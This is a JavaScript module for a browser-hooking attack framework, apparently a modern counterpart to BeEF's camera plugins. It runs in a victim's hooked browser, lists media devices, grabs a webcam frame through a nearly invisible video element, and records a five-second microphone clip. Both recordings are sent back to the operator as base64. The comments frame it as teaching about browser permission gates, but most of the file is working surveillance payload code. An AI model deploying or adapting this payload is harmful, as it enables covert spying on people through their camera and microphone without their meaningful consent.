// Media module — camera · mic · input enumeration --------------------------
// MODERN gap-fill for BeEF's camera/audio plugins. BeEF's 2015 getUserMedia
// juggling is replaced by the current stable path: getUserMedia -> draw to a
// canvas / MediaRecorder -> base64 back over the WS. The teaching beats are
// the modern gates, reported honestly:
//   * Media APIs need a SECURE CONTEXT (https or localhost). On a plain-HTTP
//     LAN page they throw — that gate is the lesson.
//   * permission: the first getUserMedia fires the prompt. Denied = denied.
//   * enumerateDevices() works WITHOUT permission: kinds + ids always, but
//     labels are blank until camera/mic permission has been granted once.
//     So on a fresh hook the device table is ids only; after a capture,
//     labels (the "Logitech C920" string) appear. Re-running the module is
//     the drill.
module.exports = {
  id: 'media',
  label: 'Camera · Mic · Devices',
  blurb: 'webcam photo · 5s mic clip · input enumeration',
  kind: 'task',

  run: `
  function rep(o){ wraith.report(o); }
  function info(t){ rep({ kind:'info', text: t }); }

  if (!window.isSecureContext) {
    info('NOT a secure context (' + location.protocol + '//' + location.hostname + '): all Media APIs are gated behind HTTPS (or localhost). This is the mixed-content/secure-context rule — the module can only list devices below.');
  }

  // ---- 0) device enumeration (no permission needed) -----------------------
  (function(){
    var md = navigator.mediaDevices;
    if (!md || !md.enumerateDevices) { info('no MediaDevices API (insecure context or old engine)'); return; }
    md.enumerateDevices().then(function(list){
      var rows = list.map(function(d){
        return [d.kind, (d.deviceId || '').slice(0, 12) + '…', d.label || '(label hidden until permission granted — re-run after a capture)'];
      });
      rep({ kind:'table', title: 'Media devices (' + list.length + ')', cols: ['kind', 'id', 'label'], rows: rows });
      var cam = list.some(function(d){ return d.kind === 'videoinput'; });
      var mic = list.some(function(d){ return d.kind === 'audioinput'; });
      info('present: camera=' + (cam ? 'yes' : 'no') + ' microphone=' + (mic ? 'yes' : 'no'));
    }).catch(function(e){ info('enumerateDevices: ' + e); });
  })();

  var secure = window.isSecureContext && navigator.mediaDevices && navigator.mediaDevices.getUserMedia;
  if (!secure) { wraith.done({ task: 'media', error: 'no media access (insecure context / no MediaDevices)' }); return; }

  // ---- 1) webcam photo ------------------------------------------------------
  function shootVideo(){
    var video = document.createElement('video');
    video.muted = true; video.playsInline = true;
    video.style.cssText = 'width:2px;height:2px;position:fixed;opacity:0.01';
    document.body.appendChild(video);
    var stream = null;
    return navigator.mediaDevices.getUserMedia({ video: { width: { ideal: 640 } }, audio: false }).then(function(s){
      stream = s;
      video.srcObject = stream;
      return new Promise(function(res, rej){
        video.onloadeddata = function(){ res(); };
        video.onerror = function(){ rej(new Error('video element failed')); };
        setTimeout(function(){ rej(new Error('camera no frame in 8s (blocked or no device)')); }, 8000);
      }).then(function(){
        var v = video.videoWidth, hh = video.videoHeight;
        var w = Math.min(v, 640), h = hh ? Math.round(w * hh / v) : 360;
        var c = document.createElement('canvas'); c.width = w; c.height = h;
        c.getContext('2d').drawImage(video, 0, 0, w, h);
        return { url: c.toDataURL('image/jpeg', 0.7), w: w, h: h };
      });
    }).then(function(r){
      rep({ kind:'media', title: 'Webcam', type: 'image', src: r.url, note: 'live frame, ' + r.w + '×' + r.h + ' jpeg' });
    }).finally(function(){
      if (stream) stream.getTracks().forEach(function(t){ t.stop(); });
    });
  }

  // ---- 2) microphone clip (5s) ----------------------------------------------
  function recAudio(){
    var DUR = 5000;
    var astream = null;
    return navigator.mediaDevices.getUserMedia({ audio: true, video: false }).then(function(stream){
      astream = stream;
      var rec = new (window.MediaRecorder || window.webkitMediaRecorder)(stream);
      var chunks = [];
      rec.ondataavailable = function(e){ if (e.data && e.data.size) chunks.push(e.data); };
      return new Promise(function(res){ rec.onstop = res; rec.start(); setTimeout(function(){ rec.stop(); }, DUR); })
        .then(function(){ return new Promise(function(res){
          var fr = new FileReader();
          fr.onloadend = function(){ res(fr.result); };
          fr.readAsDataURL(new Blob(chunks, { type: rec.mimeType || 'audio/webm' }));
        }); });
    }).then(function(url){
      rep({ kind:'media', title: 'Microphone (' + DUR / 1000 + 's)', type: 'audio', src: url, note: '5s clip' });
    }).finally(function(){
      if (astream) astream.getTracks().forEach(function(t){ t.stop(); });
    });
  }

  Promise.allSettled([shootVideo(), recAudio()]).then(function(rs){
    var failed = [];
    rs.forEach(function(r, i){
      var what = i === 0 ? 'camera' : 'microphone';
      if (r.status === 'rejected') {
        var m = String(r.reason && r.reason.message || r.reason);
        failed.push(what);
        info(what + ': ' + m + (m.indexOf('Permission') >= 0 || m.indexOf('NotAllowed') >= 0 ? ' (permission denied or prompt cancelled)' : ''));
      }
    });
    wraith.done({ task: 'media', captured: (failed.length ? [] : ['camera', 'microphone']), failed: failed });
  });
  `
};
